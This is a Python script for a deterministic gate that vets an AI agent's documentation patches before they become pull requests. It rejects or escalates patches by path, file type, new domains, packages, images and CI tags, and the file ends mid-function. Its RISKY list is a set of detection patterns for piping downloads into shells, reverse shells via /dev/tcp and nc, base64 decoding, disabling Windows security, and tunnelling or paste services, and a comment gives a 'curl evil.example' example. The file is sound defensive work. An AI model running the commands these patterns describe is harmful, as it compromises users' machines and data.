# Copyright Advanced Micro Devices, Inc.
#
# SPDX-License-Identifier: MIT

"""Deterministic gate between the fix agent and a pull request. No LLM involved.

Applies the agent's patch to a clean checkout of main, then decides:
  reject       - never publish (paths outside playbook content, binary files,
                 CI-owned fields, "AMD's", or validators fail);
  needs_human  - publish the PR, but never auto-merge it (risky commands, new
                 domains, packages, Hugging Face repos, GitHub repos or container
                 images, test-block changes, a missing zh-CN twin, a large diff);
  eligible     - may auto-merge once the reviewer model approves and every
                 check, including the hardware gate, passes.

    verify_patch.py --patch patch.diff --out verdict.json

scan_diff() runs the same content checks on any PR's diff (people's PRs and
forks too) for pr_prefetch.py; there every finding means "needs a maintainer".
"""
from __future__ import annotations

import argparse
import json
import re
import subprocess
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from common import is_agent_file  # noqa: E402

ROOT = Path.cwd()

ALLOWED_PREFIXES = (
    "playbooks/core/",
    "playbooks/supplemental/",
    "playbooks/dependencies/",
    "localized-playbooks/zh-CN/",
)
ALLOWED_FILES = ("playbooks/dependency-versions.json",)
TEXT_SUFFIXES = (".md", ".json", ".txt", ".py", ".sh", ".ps1", ".yaml", ".yml", ".toml", ".cfg", ".ini")
NEW_FILE_SUFFIXES = (".md",)
FROZEN_JSON_FIELDS = ("id", "tested_platforms", "required_platforms", "published", "published_date", "isNew")

# Non-Markdown files the gate understands well enough to let through without a maintainer.
PLAIN_DATA = ("/playbook.json", "playbooks/dependency-versions.json")
MAX_FILES = 6
MAX_LINES = 160

RISKY = [
    (r"curl[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b", "pipes a download into a shell"),
    (r"wget[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b", "pipes a download into a shell"),
    (r"\b(iex|Invoke-Expression)\b", "PowerShell Invoke-Expression"),
    (r"FromBase64String|base64\s+(-d|--decode)", "decodes base64"),
    (r"(^|[\s;&|(])sudo\s", "adds a sudo command"),
    (r"/dev/tcp/|\bnc\s+-e\b|\bncat\b.*-e\b", "opens a raw network shell"),
    (r"chmod\s+(-R\s+)?777", "chmod 777"),
    (r"rm\s+-rf\s+(/|~|\$HOME)(\s|$)", "deletes a home or root directory"),
    (r"\b(ngrok|pastebin\.com|transfer\.sh|\.onion)\b", "uses a tunnelling or paste service"),
    (r"Set-ExecutionPolicy\s+Unrestricted|Add-MpPreference|DisableRealtimeMonitoring", "weakens Windows security"),
    (r"\beval\s+[\"'$(]", "evaluates a dynamic string"),
    (r"<\(\s*(curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b", "runs a download through process substitution"),
    (r"\b(ba|z|da)?sh\s+-c\s+[\"']?\$\(\s*(curl|wget)\b", "runs a downloaded script"),
    # Only the first curl/wget on a line is tried, which keeps this linear: if a later one matches,
    # so does the first, because its first output flag comes no later and the same "&& sh" follows.
    (r"(?m)^(?:(?!\b(?:curl|wget)\b)[^\n])*\b(curl|wget)\b(?=([^\n]*?\s(?:-o|-O|--output)\s*\S))\2[^\n]*(&&|;)\s*"
     r"(sudo\s+)?(ba|z|da)?sh\s",
     "downloads a script, then runs it"),
    (r"\b(curl|wget)\b[^\n]*\|\s*(sudo\s+)?(python3?|perl|ruby|node)\b", "pipes a download into an interpreter"),
    (r"scriptblock\]::Create|\b(irm|iwr|Invoke-RestMethod|Invoke-WebRequest)\b[^\n]*\|\s*(iex|&)", "PowerShell runs downloaded code"),
    (r"\b(exec|eval)\s*\([^\n]*(urlopen|requests\.get|urllib)", "Python runs downloaded code"),
    (r"\b(pip[\d.]*|uv\s+pip)\s+install\b[^\n]*(--index-url|--extra-index-url|-i\s|--trusted-host)", "installs from another package index"),
    # Anything piped into a shell, whatever produced it: "| /bin/bash", "| tee f | sh", "| sudo -E bash".
    (r"\|\s*(?:[^\s|]*/)?(?:sudo\s+(?:-\S+\s+)*)?(?:env\s+(?:\S[^\s=]*=\S*\s+)*)?(?:ba|z|da|k)?sh\b", "pipes into a shell"),
    (r"\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]*\s[-/](?:e|ec|en|enc|enco|encodedcommand)\b", "runs an encoded PowerShell command"),
    (r"\bxxd\s+(?:-\w+\s+)*-r", "decodes hex"),
    (r"\bcertutil(?:\.exe)?\b[^\n]*-urlcache|\bbitsadmin(?:\.exe)?\b[^\n]*/transfer|\bStart-BitsTransfer\b",
     "downloads with certutil or BITS"),
]
PERF = re.compile(r"\b\d+(?:\.\d+)?\s*(?:tok(?:en)?s?/s|tokens per second|it/s|fps|TFLOPS|GB/s)\b", re.I)
# Host: everything up to a path, port, query or quote, Unicode included, so homoglyph and
# ideographic-dot hosts are seen (and flagged) rather than cut short.
URL = re.compile(r"https?://(?:([^/\s@?#]*)@)?([^\s/:?#'\"<>()\[\]{}|\\`,;]+)", re.I)
DOWNLOADER = re.compile(r"\b(?:curl|wget|aria2c|iwr|irm|Invoke-WebRequest|Invoke-RestMethod|certutil|bitsadmin"
                        r"|Start-BitsTransfer|git\s+clone)\b", re.I)
# Bare hosts ("curl evil.example/x.sh"): a run of host characters followed by "/" or ":port/". In a
# run, a host may start at its first character or after punctuation (a backslash, "%", "$", "^", "~":
# a shell or URL escape can sit right before the real host), never after a letter, digit, "_", "@",
# "-", "/", ":" or ".". Labels are not empty and the last one starts with a letter; a trailing dot
# ("evil.example./x") still names the same host. bare_hosts() reads each run once (linear); a single
# regex for this restarts inside the run and is quadratic.
_HOST_RUN = re.compile(r"[^\s/:'\"`<>()\[\]{}|;&,=]+")
_HOST_END = re.compile(r"(?::\d+)?/")
_NO_HOST_AFTER = re.compile(r"[\w@/.:-]")
_HOST_LETTER = re.compile(r"[^\W\d_]")
# A tag may span lines, as the test harness reads it; its body stops at the next "<" so a run
# of tag openings is scanned once (linear, not quadratic).
TEST_TAG = re.compile(r"<!--\s*@(test|device|os|require|setup|hidden|var|prereq)[^<>]*-->")
ANY_TAG = re.compile(r"<!--\s*@[\w-]")
CONTROL = re.compile(r"[\x00-\x08\x0b-\x1f\x7f-\x9f\u2028\u2029\u200b-\u200f\u202a-\u202e\u2066-\u2069]")
POSSESSIVE = re.compile(r"\bAMD['’]s\b")
PUBLIC_AMD_HOSTS = ("www.amd.com", "amd.com", "rocm.docs.amd.com", "ryzenai.docs.amd.com", "account.amd.com",
                    "community.amd.com", "gpuopen.com", "rocm.blogs.amd.com", "repo.amd.com", "rocm.nightlies.amd.com",
                    "stable.repo.amd.com", "drivers.amd.com", "developer.amd.com", "docs.amd.com")


# Supply-chain identities. A new one of these is a new thing users will download and run,
# even on a host the repo already links (pypi.org, huggingface.co, github.com, a registry).
LONG = 2000            # lines longer than this are not regex-scanned (cost); they need a maintainer instead
STOP = r"[^\n#|;&`)]"  # a command's arguments end at a comment, pipe, separator, backtick or ")"
PIP_CMD = re.compile(rf"\b(?:pip[\d.]*(?:\.exe)?|uv\s+pip|python[\d.]*(?:\.exe)?\s+-m\s+pip|py\s+(?:-[\d.]+\s+)?-m\s+pip|pipx|uv\s+tool"
                     rf"|conda|mamba|micromamba)\s+install\b({STOP}*)|\buv\s+add\b({STOP}*)|\buvx\s+({STOP}*)", re.I)
NPM_CMD = re.compile(rf"\b(?:npm|pnpm|yarn|bun)\s+(?:install|i|add|exec|dlx|x)\b({STOP}*)|\b(?:npx|bunx|pnpx)\s+({STOP}*)",
                     re.I)
CHANNEL = re.compile(r"\b(?:conda|mamba|micromamba)\b[^\n|;&]*?\s(?:-c|--channel)[\s=]+([\w./:-]+)", re.I)
APT_SOURCE = re.compile(r"\badd-apt-repository\s+(?:-\w+\s+)*[\"']?([^\s\"']+)|\b(?:choco|scoop)\s+(?:install|bucket\s+add)"
                        r"\s+(?:-\S+\s+)*([\w.-]+)", re.I)
WINGET_CMD = re.compile(rf"\bwinget\s+install\b({STOP}*)", re.I)
HF_REF = r"([A-Za-z0-9][\w.-]*/[\w.-]+)"
HF_FORMS = [
    re.compile(r"(?:huggingface\.co|hf\.co)/(?:(?:datasets|spaces|models)/)?" + HF_REF, re.I),
    re.compile(r"\b(?:from_pretrained|load_dataset|snapshot_download|hf_hub_download|pipeline)\([^)\n]*?[\"']"
               + HF_REF + r"[\"']", re.I),
    re.compile(r"\b(?:repo_id|model_id|model|model_name|pretrained_model_name_or_path|base_model)\s*[:=]\s*[\"']"
               + HF_REF + r"[\"']", re.I),
    re.compile(r"(?:\s-hf|--hf-repo|--model|--model-id|--model-path|--checkpoint|--tokenizer|\bserve)[\s=]+[\"']?"
               + HF_REF, re.I),
]
HF_DOWNLOAD = re.compile(rf"\b(?:hf|huggingface-cli)\s+download\b({STOP}*)", re.I)
HF_VALUE_FLAGS = {"--local-dir", "--include", "--exclude", "--revision", "--repo-type", "--cache-dir", "--token",
                  "--max-workers"}
LOCAL_MODEL = re.compile(r"\b(?:ollama\s+(?:pull|run)|lemonade(?:-server)?\s+(?:pull|run)|lms\s+get)\s+"
                         r"[\"']?([A-Za-z0-9][\w.:/-]*)", re.I)
GH_REPO = re.compile(r"(?:github\.com[:/]|raw\.githubusercontent\.com/)([\w.-]+/[\w.-]+?)(?:\.git)?"
                     r"(?=[/\s)\"'#?>\]`:]|$)|\bgh\s+repo\s+clone\s+([\w.-]+/[\w.-]+)"
                     r"|\bgh\s+(?:release|run|api|workflow|repo)\b[^\n|;&]*?\s(?:-R|--repo)[\s=]+([\w.-]+/[\w.-]+)", re.I)
IMAGE_CMD = re.compile(rf"\b(?:docker|podman|nerdctl)\s+(?:(?:container|image)\s+)?(?:pull|run|create)\b({STOP}*)",
                       re.I)
# Compose/Kubernetes "image:" (any case) and a Dockerfile FROM (upper case only, and not
# Python's "from x import y").
IMAGE_LINE = re.compile(r"^\s*(?:-\s*)?(?:(?i:image):\s*|FROM\s+(?:--platform=\S+\s+)?)[\"']?([^\s\"'#]+)(?!\s+import\b)",
                        re.M)
IMAGE = re.compile(r"^[A-Za-z0-9][\w.-]*(?::\d+)?(?:/[\w.-]+)*(?::[\w.-]+|@sha256:[0-9a-f]+)?$")
DOCKER_VALUE_FLAGS = {"-v", "--volume", "-p", "--publish", "-e", "--env", "--env-file", "--name", "--network", "--net",
                      "--device", "--group-add", "-w", "--workdir", "--ipc", "--shm-size", "--security-opt",
                      "--cap-add", "--cap-drop", "--entrypoint", "-u", "--user", "--mount", "--gpus", "--runtime",
                      "-h", "--hostname", "--platform", "--pull", "--label", "-l", "--add-host", "--ulimit", "-m",
                      "--memory", "--cpus", "--restart", "--log-driver", "--log-opt", "--tmpfs", "--dns",
                      "--userns", "--pid", "--cgroupns", "--stop-signal", "--health-cmd", "--init-path"}
PIP_VALUE_FLAGS = {"-r", "--requirement", "-c", "--constraint", "-e", "--editable", "-i", "--index-url",
                   "--extra-index-url", "-f", "--find-links", "-t", "--target", "--prefix", "--root",
                   "--trusted-host", "--python", "-p", "--platform", "--python-version", "--implementation",
                   "--abi", "--only-binary", "--no-binary", "--src", "--upgrade-strategy", "--progress-bar",
                   "-n", "--name", "-c", "--channel", "--from", "--with", "--index", "--default-index"}
TOK_STRIP = "\"'`()[],"


def _tokens(args: str, value_flags: set[str]):
    """Positional tokens of a command line, skipping flags and the values of flags that take one."""
    skip = False
    for tok in args.split():
        tok = tok.strip(TOK_STRIP)
        if skip:
            skip = False
            continue
        if tok in value_flags:
            skip = True
            continue
        if tok and not tok.startswith("-"):
            yield tok


def _pip_names(args: str) -> set[str]:
    out = set()
    for tok in _tokens(args, PIP_VALUE_FLAGS):
        if tok.startswith((".", "/", "~", "$", "%", "<", "{", "=", "git+", "http")) or "\\" in tok:
            continue
        name = re.split(r"[\[<>=!~;@ (]", tok, maxsplit=1)[0]
        if re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]*", name) and not name.endswith((".txt", ".whl", ".toml", ".")):
            out.add(re.sub(r"[-_.]+", "-", name).lower())
    return out


def _npm_names(args: str) -> set[str]:
    out = set()
    for tok in _tokens(args, {"--prefix", "--registry", "-C", "--cwd"}):
        m = re.match(r"^(@[\w.-]+/[\w.-]+|[A-Za-z0-9][\w.-]*)", tok)
        if m and not tok.startswith((".", "/", "$", "<")):
            out.add(m.group(1).lower())
    return out


def _image_id(tok: str) -> str:
    """Container image without tag or digest, registry kept: docker.io for the default."""
    ref = tok.split("@", 1)[0]
    first, _, rest = ref.partition("/")
    if not (rest and ("." in first or ":" in first or first == "localhost")):
        ref = "docker.io/" + (ref if "/" in ref else "library/" + ref)
    ref = re.sub(r":[\w.-]+$", "", ref)
    ref = re.sub(r"^index\.docker\.io/", "docker.io/", ref)
    return ref.lower()


IDENTITY_KINDS = ("package", "npm package", "winget package", "hugging face repo", "local model", "github repo",
                  "container image", "conda channel", "system package source")


def identities(text: str) -> dict[str, set[str]]:
    """Packages, models, repos and container images named in text (lines over LONG are skipped)."""
    found = {k: set() for k in IDENTITY_KINDS}
    for line in text.split("\n"):
        if len(line) > 2 * LONG:
            continue
        for m in PIP_CMD.finditer(line):
            found["package"] |= _pip_names(next((g for g in m.groups() if g), ""))
        for m in NPM_CMD.finditer(line):
            found["npm package"] |= _npm_names(next((g for g in m.groups() if g), ""))
        for m in WINGET_CMD.finditer(line):
            toks = list(_tokens(m.group(1), {"--source", "-s", "--version", "-v", "--scope"}))
            ident = re.search(r"(?:--id|-e\s+--id)[\s=]+([\w.-]+)", m.group(1))
            if ident or toks:
                found["winget package"].add((ident.group(1) if ident else toks[0]).lower())
        for rx in HF_FORMS:
            for m in rx.finditer(line):
                found["hugging face repo"].add(m.group(1).split(":")[0].lower().rstrip("."))
        for m in HF_DOWNLOAD.finditer(line):
            repo = next((t for t in _tokens(m.group(1), HF_VALUE_FLAGS) if re.fullmatch(HF_REF, t)), None)
            if repo:
                found["hugging face repo"].add(repo.lower())
        for m in LOCAL_MODEL.finditer(line):
            found["local model"].add(m.group(1).lower().rstrip("."))
        for m in GH_REPO.finditer(line):
            found["github repo"].add(re.sub(r"\.git$", "", next(g for g in m.groups() if g).lower().rstrip(".")))
        for m in CHANNEL.finditer(line):
            found["conda channel"].add(m.group(1).lower())
        for m in APT_SOURCE.finditer(line):
            found["system package source"].add((m.group(1) or m.group(2)).lower())
        for m in IMAGE_CMD.finditer(line):
            toks = [t for t in _tokens(m.group(1), DOCKER_VALUE_FLAGS) if "=" not in t]
            img = toks[0] if toks else None
            if img and IMAGE.match(img) and re.match(r"[A-Za-z]", img):
                found["container image"].add(_image_id(img))
            # A value flag missing from DOCKER_VALUE_FLAGS shifts the first positional; any later
            # token that looks like an image reference (has a "/" or a ":tag") counts too.
            for tok in toks[1:]:
                if ("/" in tok or re.search(r":[\w.-]+$", tok)) and IMAGE.match(tok) and re.match(r"[A-Za-z]", tok):
                    found["container image"].add(_image_id(tok))
        for m in IMAGE_LINE.finditer(line):
            if IMAGE.match(m.group(1)) and re.match(r"[A-Za-z]", m.group(1)):
                found["container image"].add(_image_id(m.group(1)))
    return found


def join_continuations(text: str) -> str:
    """Join shell and PowerShell line continuations so a command split over lines is seen whole."""
    return re.sub(r"[\\`]\r?\n\s*", " ", text)


def git(*args: str, check: bool = True) -> subprocess.CompletedProcess:
    return subprocess.run(["git", *args], cwd=ROOT, capture_output=True, text=True, check=check)


def base_text() -> str:
    """All playbook content on the base commit (HEAD of the current checkout, before any patch)."""
    return git("grep", "-hI", "-e", "", "HEAD", "--", "playbooks", "localized-playbooks", check=False).stdout


def known_domains(text: str | None = None) -> set[str]:
    """Hosts already linked from playbook content on the base commit (not the patched tree)."""
    text = base_text() if text is None else text
    return {m.group(2).lower().rstrip(".") for line in text.splitlines() if len(line) <= 2 * LONG
            for m in URL.finditer(line)}


def known_identities(text: str | None = None) -> dict[str, set[str]]:
    """Identities already named in playbook content on the base commit."""
    return identities(join_continuations(base_text() if text is None else text))


def _header_name(rest: str) -> str | None:
    """The path in "a/P b/P" when both sides are the same (every change but a rename or copy).
    Splitting on " b/" is ambiguous when P itself contains " b/"; the length is not."""
    if (len(rest) - 5) % 2:
        return None
    n = (len(rest) - 5) // 2
    name = rest[2:2 + n]
    return name if rest == f"a/{name} b/{name}" else None


def parse_patch(patch: str) -> dict[str, dict]:
    """Per file: added and removed lines with their line numbers, new/deleted/binary flags, and
    each hunk's text before and after the change (context plus removed, context plus added) so
    checks see whole commands. Paths come from "rename to", "+++ b/" or "--- a/" lines when
    present, else from a header whose two sides match; a file whose path cannot be read for
    certain gets the key "<unknown path N>", which allowed_path() rejects."""
    records: list[dict] = []
    cur, in_hunk, old_no, new_no = None, False, 0, 0
    for line in patch.split("\n"):   # never splitlines(): \f, \x85, U+2028 would hide the rest of a line
        line = line.removesuffix("\r")
        if line.startswith("diff --git "):
            cur = {"added": [], "removed": [], "added_at": [], "removed_at": [], "new": False, "deleted": False,
                   "binary": False, "renamed_from": None, "before": [], "after": [], "mode": "100644",
                   "_header": _header_name(line[len("diff --git "):]), "_to": None, "_plus": None, "_minus": None}
            records.append(cur)
            in_hunk = False
        elif cur is None:
            continue
        elif line.startswith("@@"):
            m = re.match(r"@@ -(\d+)(?:,\d+)? \+(\d+)(?:,\d+)? @@", line)
            old_no, new_no = (int(m.group(1)), int(m.group(2))) if m else (0, 0)
            in_hunk = True
            cur["before"].append("")  # a blank line between hunks ends any continuation
            cur["after"].append("")
        elif not in_hunk:
            if line.startswith("new file mode"):
                cur["new"] = True
                cur["mode"] = line.rsplit(" ", 1)[-1]
            elif line.startswith("new mode "):
                cur["mode"] = line.rsplit(" ", 1)[-1]
            elif line.startswith("index ") and len(line.split()) == 3:
                cur["mode"] = line.split()[2]
            elif line.startswith("deleted file mode"):
                cur["deleted"] = True
            elif line.startswith(("rename from ", "copy from ")):
                cur["renamed_from"] = line.split(" ", 2)[2]
            elif line.startswith(("rename to ", "copy to ")):
                cur["_to"] = line.split(" ", 2)[2]
            elif line.startswith("+++ "):   # git ends a name that has a space with a tab
                cur["_plus"] = line[6:].removesuffix("\t") if line.startswith("+++ b/") else None
            elif line.startswith("--- "):
                cur["_minus"] = line[6:].removesuffix("\t") if line.startswith("--- a/") else None
            elif line.startswith("Binary files") or line.startswith("GIT binary patch"):
                cur["binary"] = True
        elif line.startswith("+"):
            cur["added"].append(line[1:])
            cur["added_at"].append(new_no)
            cur["after"].append(line[1:])
            new_no += 1
        elif line.startswith("-"):
            cur["removed"].append(line[1:])
            cur["removed_at"].append(old_no)
            cur["before"].append(line[1:])
            old_no += 1
        elif line.startswith(" ") or line == "":
            cur["before"].append(line[1:])
            cur["after"].append(line[1:])
            old_no += 1
            new_no += 1
    files: dict[str, dict] = {}
    for i, r in enumerate(records):
        name = r.pop("_to") or r.pop("_plus") or (r.pop("_minus") if r["deleted"] else None) or r["_header"]
        for k in ("_to", "_plus", "_minus", "_header"):
            r.pop(k, None)
        files[name if name and not name.startswith('"') else f"<unknown path {i}>"] = r
    return files


def allowed_path(path: str) -> bool:
    if is_agent_file(path) or ".git" in path.split("/") or any(c in path for c in "\\\"\t\n\r"):
        return False
    return path in ALLOWED_FILES or (path.startswith(ALLOWED_PREFIXES) and ".." not in path.split("/"))


def git_paths(patch: str) -> set[str] | None:
    """The paths git itself reads from the patch (git apply --numstat -z), or None if it cannot."""
    r = subprocess.run(["git", "apply", "--numstat", "-z", "-"], input=patch.encode("utf-8"), capture_output=True,
                       cwd=ROOT)
    if r.returncode != 0:
        return None
    out, fields = set(), r.stdout.decode("utf-8", "replace").split("\0")
    i = 0
    while i < len(fields):
        f = fields[i]
        if not f:
            i += 1
            continue
        cols = f.split("\t")
        if len(cols) == 3 and cols[2]:
            out.add(cols[2])
            i += 1
        else:  # rename or copy: "added\tdeleted\t" then old and new paths as their own fields
            out.update(x for x in fields[i + 1:i + 3] if x)
            i += 3
    return out


# @setup is a one-line tag (its command is an attribute, so any change to it is a tag-line
# change); only @test opens a block of commands.
TESTED_BLOCK = re.compile(r"<!--\s*@test:id\b")
TESTED_END = re.compile(r"<!--\s*@test:end\b")


def tested_block_changed(path: str, f: dict) -> bool:
    """Whether an added line lands inside, or a removed line came from, a block CI runs.
    Needs the patched tree (ROOT) and git HEAD for the old text."""
    new = ROOT / path
    old = git("show", f"HEAD:{path}", check=False)
    new_lines = tested_line_numbers(new.read_text(encoding="utf-8", errors="replace")) if new.is_file() else set()
    old_lines = tested_line_numbers(old.stdout) if old.returncode == 0 else set()
    return bool(set(f.get("added_at", [])) & new_lines or set(f.get("removed_at", [])) & old_lines)


def tested_line_numbers(text: str) -> set[int]:
    """1-based numbers of the lines inside @test blocks: what hardware CI runs."""
    out, inside = set(), False
    for no, line in enumerate(text.split("\n"), 1):   # numbered like git: only \n ends a line
        if TESTED_BLOCK.search(line):
            inside = True
        elif TESTED_END.search(line):
            inside = False
        elif inside:
            out.add(no)
    return out


def zh_twin(path: str) -> str | None:
    """playbooks/<track>/<id>/X -> localized-playbooks/zh-CN/<track>/<id>/X, if that exists on main."""
    m = re.match(r"playbooks/(core|supplemental|dependencies)/(.+)$", path)
    if not m:
        return None
    twin = f"localized-playbooks/zh-CN/{m.group(1)}/{m.group(2)}"
    return twin if (ROOT / twin).exists() else None


def json_frozen_changes(path: str) -> list[str]:
    """Frozen playbook.json fields that differ between main and the patched file."""
    if not path.endswith("playbook.json"):
        return []
    try:
        before = json.loads(git("show", f"HEAD:{path}").stdout)
        after = json.loads((ROOT / path).read_text(encoding="utf-8"))
    except (subprocess.CalledProcessError, json.JSONDecodeError, OSError):
        return [f"{path}: cannot compare (new or invalid JSON)"]
    return [f"{path}: {k}" for k in FROZEN_JSON_FIELDS if before.get(k) != after.get(k)]


def playbook_of(path: str) -> str | None:
    m = re.match(r"(?:localized-playbooks/zh-CN/)?playbooks?/(?:core|supplemental)/([^/]+)/", path) \
        or re.match(r"localized-playbooks/zh-CN/(?:core|supplemental)/([^/]+)/", path)
    return m.group(1) if m else None


def run_validators() -> tuple[list[str], list[str]]:
    """(reject, human). The playbook validator is a hard gate. The issue-template check is
    advisory in CI too (continue-on-error), and fails on main whenever a new playbook lands
    before the template regen PR merges, so it only asks for a maintainer."""
    reject, human = [], []
    r = subprocess.run(["python3", ".github/scripts/validate_playbooks.py"], cwd=ROOT, capture_output=True, text=True)
    if r.returncode != 0:
        reject.append(f"validate_playbooks.py failed: {(r.stdout + r.stderr).strip()[-600:]}")
    cmd = ["python3", ".github/scripts/gen_issue_template_playbooks.py", "--check"]
    r = subprocess.run(cmd, cwd=ROOT, capture_output=True, text=True)
    if r.returncode != 0:
        human.append("gen_issue_template_playbooks.py --check failed: the issue template may need regenerating "
                     f"({(r.stdout + r.stderr).strip()[-300:]})")
    return reject, human


def _risky_counts(text: str) -> dict[str, int]:
    """How often each risky pattern matches, line by line (bounded cost: long lines are skipped)."""
    counts: dict[str, int] = {}
    for line in join_continuations(text).split("\n"):
        if len(line) > 2 * LONG:
            continue
        for pat, why in RISKY:
            n = len(re.findall(pat, line, re.I))
            if n:
                counts[why] = counts.get(why, 0) + n
    return counts


def bare_hosts(line: str) -> list[str]:
    """The bare hosts in one line, in order (see _HOST_RUN)."""
    out = []
    for run in _HOST_RUN.finditer(line):
        if not _HOST_END.match(line, run.end()):
            continue
        text = run.group()
        body = text[:-1] if text.endswith(".") else text
        last = body.rfind(".")
        if last < 1 or len(body) - last < 3 or not _HOST_LETTER.match(body, last + 1):
            continue   # the last label needs a letter and one more character
        # A host starts after the last empty label (a leading "." or ".."), at a character that is
        # the run's first or follows punctuation.
        j = body.rfind("..", 0, last + 1)
        floor = j + 1 if j >= 0 else (0 if body.startswith(".") else -1)
        for p in range(floor + 1, last):
            at = run.start() + p
            if body[p] != "." and (at == 0 or not _NO_HOST_AFTER.match(line[at - 1])):
                out.append(text[p:])
                break
    return out


def content_checks(path: str, f: dict, domains: set[str] | None,
                   known: dict[str, set[str]] | None) -> tuple[list[str], list[str]]:
    """(reject, human) findings for one file of a patch. Commands are judged on each hunk's
    text before and after the change, so editing only one line of a multi-line command counts.
    domains/known are what the base commit already names; None skips the "new" checks."""
    reject, human = [], []
    if any(CONTROL.search(line) for line in f["added"]):
        # Form feeds, lone carriage returns, bidi and zero-width characters can hide part of a
        # line from a reviewer, or from this gate, while a shell still runs it.
        reject.append(f"{path}: adds a control, bidirectional or zero-width character")
    if any(len(line) > LONG for line in f["added"]):
        human.append(f"{path}: adds a line over {LONG} characters (too long to check automatically)")
    if any(len(line) > 2 * LONG for line in join_continuations("\n".join(f.get("after", f["added"]))).split("\n")):
        human.append(f"{path}: has a continued command over {2 * LONG} characters (too long to check automatically)")
    added = "\n".join(line for line in f["added"] if len(line) <= LONG)
    before = "\n".join(line for line in f.get("before", f["removed"]) if len(line) <= LONG)
    after = "\n".join(line for line in f.get("after", f["added"]) if len(line) <= LONG)
    # A risky command counts when there are more of them after the change, or when any risky
    # command (continuations joined) is not byte-identical to one that was there before: rewriting
    # `curl … | sudo bash` in place keeps the count but changes what runs.
    was = _risky_counts(before)
    for why, n in _risky_counts(after).items():
        if n > was.get(why, 0):
            human.append(f"{path}: {why}")
    old_cmds = set(join_continuations(before).split("\n"))
    for cmd in join_continuations(after).split("\n"):
        if cmd in old_cmds or len(cmd) > 2 * LONG:
            continue
        for why in _risky_counts(cmd):
            human.append(f"{path}: {why} (changed command)")
    if POSSESSIVE.search(added):
        reject.append(f"{path}: uses the possessive \"AMD's\" (brand rule)")
    if PERF.search(added):
        human.append(f"{path}: adds what looks like a performance number")
    hosts = [(m.group(2), m.group(1) is not None) for m in URL.finditer(added)]
    # A download command can name a host without a scheme ("curl evil.example/x.sh").
    for line in added.split("\n"):
        if DOWNLOADER.search(line):
            hosts += [(h, False) for h in bare_hosts(URL.sub(" ", line))]
    for raw, userinfo in hosts:
        host = raw.lower().rstrip(".")
        if userinfo:
            human.append(f"{path}: adds a URL with a user name or credentials before the host ({host})")
        if not host.isascii():
            human.append(f"{path}: adds a URL whose host has non-ASCII characters ({ascii(host)[1:-1]})")
            continue
        if re.fullmatch(r"127(?:\.\d{1,3}){3}|0\.0\.0\.0|\[::1?\]", host):
            continue   # this machine (a local server's port), not a download source
        if re.fullmatch(r"[\d.]+|\[[0-9a-f:.]+\]|0x[0-9a-f]+", host):
            human.append(f"{path}: adds a URL with a numeric IP host ({host})")
            continue
        if re.fullmatch(r"[a-z]+", host):
            continue   # one plain word (http://localhost, http://j in a test): not a public host
        if host.endswith(".amd.com") and host not in PUBLIC_AMD_HOSTS:
            reject.append(f"{path}: adds an internal AMD host ({host})")
        elif domains is not None and host not in domains:
            human.append(f"{path}: adds a link to a new domain ({host})")
    if known is not None:
        now, then = identities(join_continuations(after)), identities(join_continuations(before))
        for kind, names in now.items():
            for name in sorted(names - then.get(kind, set()) - known.get(kind, set())):
                human.append(f"{path}: adds a new {kind} ({name})")
    # Every <!-- @... --> tag line steers hardware CI: @var values are pasted into test
    # commands, @prereq and @require pull in install steps. Any change needs a maintainer.
    if any(ANY_TAG.search(line) for line in f["added"] + f["removed"]):
        human.append(f"{path}: changes a CI tag line (@test, @var, @prereq, @require, ...)")
    tags_before = sorted(TEST_TAG.findall("\n".join(f["removed"])))
    tags_after = sorted(TEST_TAG.findall(added))
    if TEST_TAG.search("\n".join(f["removed"])) or TEST_TAG.search(added):
        if tags_before != tags_after or [l for l in f["added"] if TEST_TAG.search(l)] != \
                [l for l in f["removed"] if TEST_TAG.search(l)]:
            human.append(f"{path}: changes test, device or OS tags (hardware CI selects tests from main)")
    return reject, human


def scan_diff(diff: str) -> list[str]:
    """Content findings for any PR diff, checked against the base commit in the current
    checkout (main). Each one means the PR needs a maintainer before it merges."""
    files = parse_patch(diff)
    text = base_text()
    domains, known = known_domains(text), known_identities(text)
    out: list[str] = []
    for path, f in files.items():
        r_, h_ = content_checks(path, f, domains, known)
        out += r_ + h_
    return sorted(set(out))


def evaluate(patch: str, apply: bool = True) -> dict:
    files = parse_patch(patch)
    reject, human = [], []
    if not files:
        return {"status": "reject", "reasons": ["the patch is empty"], "human": [], "files": [], "playbooks": [],
                "changed_lines": 0}

    text = base_text() if apply else ""
    domains = known_domains(text) if apply else set()
    known = known_identities(text) if apply else None
    if apply:
        (ROOT / ".agent-patch.diff").write_text(patch, encoding="utf-8")
        r = git("apply", "--index", "--whitespace=nowarn", ".agent-patch.diff", check=False)
        (ROOT / ".agent-patch.diff").unlink(missing_ok=True)
        if r.returncode != 0:
            return {"status": "reject", "reasons": [f"the patch does not apply to main: {r.stderr.strip()[:300]}"],
                    "human": [], "files": sorted(files), "playbooks": [], "changed_lines": 0}
        # The paths checked here must be the paths git wrote.
        mine = set(files) | {f["renamed_from"] for f in files.values() if f["renamed_from"]}
        theirs = git_paths(patch)
        if theirs is None or theirs != mine:
            return {"status": "reject", "reasons": ["could not tell for certain which files the patch changes"],
                    "human": [], "files": sorted(files), "playbooks": [], "changed_lines": 0}

    changed_lines = 0
    for path, f in files.items():
        changed_lines += len(f["added"]) + len(f["removed"])
        if not allowed_path(path) or (f["renamed_from"] and not allowed_path(f["renamed_from"])):
            reject.append(f"{path}: outside the paths the agent may change")
            continue
        if f["binary"] or not path.endswith(TEXT_SUFFIXES):
            reject.append(f"{path}: binary or unsupported file type")
        if f.get("mode", "100644") != "100644":
            reject.append(f"{path}: file mode {f['mode']} (only regular, non-executable files; no symlinks or submodules)")
        if not path.endswith(".md") and not path.endswith(PLAIN_DATA):
            # Compose files, workflow JSON, requirements and registry.json are run or read by
            # hardware tests; RISKY and the identity checks do not understand them.
            human.append(f"{path}: changes a file that tests or install steps may run (not Markdown)")
        if f["deleted"]:
            human.append(f"{path}: deletes a file")
        if f["new"] and not path.endswith(NEW_FILE_SUFFIXES):
            human.append(f"{path}: adds a new non-Markdown file")
        if path.endswith((".py", ".sh", ".ps1")):
            human.append(f"{path}: changes an executable script")
        if apply:
